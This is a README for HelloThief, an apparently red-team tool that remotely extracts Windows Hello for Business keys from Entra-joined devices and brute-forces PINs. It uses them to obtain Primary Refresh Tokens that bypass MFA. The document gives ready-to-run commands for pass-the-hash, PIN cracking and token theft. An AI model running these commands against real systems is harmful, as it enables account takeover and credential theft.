# HelloThief

```
  _   _      _ _     _____ _     _      __
 | | | | ___| | | __|_   _| |__ (_) ___ / _|
 | |_| |/ _ \ | |/ _ \| | | '_ \| |/ _ \ |_
 |  _  |  __/ | | (_) | | | | | | |  __/  _|
 |_| |_|\___|_|_|\___/|_| |_| |_|_|\___|_|
```

Remote Windows Hello for Business key extraction and Entra ID authentication. Pulls WHfB private keys from Entra joined Windows devices over SMB, decrypts them via DPAPI, and authenticates to Entra ID for a Primary Refresh Token (PRT) with MFA claim satisfied.

**Author:** Justin Mahon, TrustedSec

## What It Does

HelloThief performs the full WHfB attack chain in a single tool:

1. Connects to the target over SMB (C$ share) and collects NGC containers, CNG keys, DPAPI master keys, and SYSTEM/SECURITY registry hives
2. Extracts DPAPI_SYSTEM LSA secret from the hives and decrypts system scope master keys
3. Parses NGC container structure to identify the protector key GUID and encrypted InputData
4. Decrypts the protector CNG key using the master key + user PIN to extract the RSA private key
5. RSA decrypts InputData to extract DecryptPIN and SignPIN
6. Decrypts the authentication key (login.windows.net binding) using SignPIN
7. Signs a nested JWT with the auth key and device transport key to request a PRT from Entra ID
8. Exchanges the PRT for access tokens against Microsoft Graph, Azure Management, and other resources

The tool also supports cached password recovery via DPAPI vault decryption, WAM/TokenBroker token cache extraction, Proof of Possession (PoP) token signing for Token Protection bypass, and CacheData CredKey extraction from the CloudAP cache.

## Requirements

**Target:** Windows 10/11 Entra joined device with WHfB enrolled using Software KSP (no TPM). TPM backed keys cannot be extracted remotely.

**Access:** Local administrator credentials on the target (password, NTLM hash, or LM hash) for SMB and remote registry access.

**Python 3.8+** with the following packages:

```
pip install impacket dpapick3 pycryptodome cryptography pyjwt requests
```

| Package | Purpose |
|---|---|
| impacket | SMB connection, remote registry, service control |
| dpapick3 | DPAPI master key and blob decryption |
| pycryptodome | RSA operations, AES, PKCS1 v1.5 |
| cryptography | ECDSA/ECDH key operations, x509 cert parsing, PBKDF2 |
| pyjwt | JWT creation and signing for Entra ID auth |
| requests | HTTP requests to Azure AD token endpoints |

## Usage

### Remote Extraction (Known PIN)

```bash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --pin 1397
```

### Remote Extraction with NTLM Hash

```bash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator --nthash aad3b435b51404eeaad3b435b51404ee
```

### PIN Brute Force (4 Digit Numeric)

```bash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --pin-brute --pin-length 4
```

### PIN Brute Force (Alphanumeric)

```bash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --pin-brute --pin-complex
```

### PIN Brute Force (Wordlist)

```bash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --pin-wordlist pins.txt
```

### Export Hashcat Hash Only (Mode 28100)

```bash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --hashcat-only
```

Then crack offline:

```bash
# Numeric PIN
hashcat -m 28100 whfb_pin.hc28100 -a 3 ?d?d?d?d?d?d?d?d

# Alphanumeric PIN
hashcat -m 28100 whfb_pin.hc28100 -a 3 ?a?a?a?a?a?a?a?a
```

### Full Chain with Entra ID Authentication

```bash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' \
    --pin 1397 --entra-user victim@contoso.onmicrosoft.com
```

### Full Chain with Password Recovery and Token Extraction

```bash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' \
    --pin 1397 --entra-user victim@contoso.onmicrosoft.com \
    --recover-password --tokens
```

### PoP Token Signing (Token Protection Bypass)

```bash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' \
    --pin 1397 --entra-user victim@contoso.onmicrosoft.com --pop
```

### Offline Mode (Pre Collected Artifacts)

If you already have the artifacts (from manual collection, another tool, or a previous HelloThief run):

```bash
python3 hellothief.py offline --loot-dir ./loot --pin 1397 --entra-user victim@contoso.onmicrosoft.com
```

Expected directory structure for offline mode:

```
loot/
├── Ngc/                    # NGC container directory
├── CryptoKeys/             # CNG key files
├── MasterKeys/             # DPAPI master key files
├── SYSTEM                  # SYSTEM registry hive
├── SECURITY                # SECURITY registry hive
├── MachineCryptoKeys/      # (optional) Machine scope CNG keys
├── SystemMasterKeys/       # (optional) System scope master keys
├── Certs/                  # (optional) Device certificates
└── TokenCache/             # (optional) WAM token broker cache
```

## Output

HelloThief writes all extracted material to the loot directory:

| File | Contents |
|---|---|
| `whfb_{guid}.pem` | Decrypted WHfB protector RSA key |
| `auth_key_{userid}.pem` | Entra ID authentication key (login.windows.net) |
| `vault_key_{userid}.pem` | Vault decryption key |
| `device_rsa.pem` | Device RSA private key |
| `device.pem` | Device certificate (PEM) |
| `transport_{kid}.pem` | ECDSA P256 transport key |
| `prt.txt` | Primary Refresh Token |
| `session_key.txt` | PRT session key |
| `token_*.json` | Access tokens per resource |
| `pop_*.txt` | PoP signed JWTs |
| `recovered_password_{userid}.txt` | Recovered cached Entra password |
| `whfb_pin_{userid}.hc28100` | Hashcat hash for offline cracking |
| `wam_tokens/` | Extracted WAM/TokenBroker cached tokens |

All PEM keys are exported in roadtx compatible format. If HelloThief cannot obtain a session key (e.g., ECDH negotiation fails), it prints the equivalent roadtx commands to continue manually.

## How the Attack Works

### WHfB Key Storage

When a user enrolls in Windows Hello for Business, Windows generates an RSA key pair. The private key is encrypted with a CNG key derived from the user's PIN via PBKDF2. The encrypted key material lives in the NGC container under `C:\Windows\ServiceProfiles\LocalService\AppData\Local\Microsoft\Ngc`. The CNG keys that protect it are stored separately and themselves protected by DPAPI system master keys.

### PIN Derivation

The PIN is not stored anywhere on disk. Instead, it is used as input to PBKDF2-SHA256 along with a per key salt and round count (stored in the CNG key file properties) to derive an AES key that decrypts the CNG private key material. This means PIN brute forcing is a local operation against the extracted key file with no lockout.

### PRT Acquisition

After extracting the WHfB authentication key and device transport key, HelloThief constructs a nested JWT: an inner JWT signed with the WHfB auth key containing the user's UPN and a nonce, wrapped in an outer JWT signed with the device transport key. This is submitted to `login.microsoftonline.com/common/oauth2/token` to obtain a PRT. The PRT comes back with an encrypted session key (JWE) that HelloThief decrypts using the transport key (RSA-OAEP or ECDH-ES depending on PRT version).

### Why MFA is Satisfied

The PRT obtained through WHfB key authentication carries the MFA claim because WHfB itself is a multi factor authentication method (something you have: the device with the key, something you know: the PIN). This means the resulting access tokens bypass Conditional Access policies that require MFA.

## Limitations

**TPM backed keys:** If WHfB enrollment used a TPM, the private key is hardware bound and cannot be extracted. HelloThief detects this (Platform Crypto Provider) and skips those containers.

**Cloud Trust vs Key Trust:** HelloThief targets Key Trust deployments where the NGC authentication key is registered directly with Entra ID. Cloud Trust deployments use a different flow involving a Kerberos TGT from Azure AD.

**Network connectivity:** PRT acquisition and token exchange require outbound HTTPS to `login.microsoftonline.com` and `login.microsoft.com` from wherever you run the tool.

## License

For authorized security testing and research only.
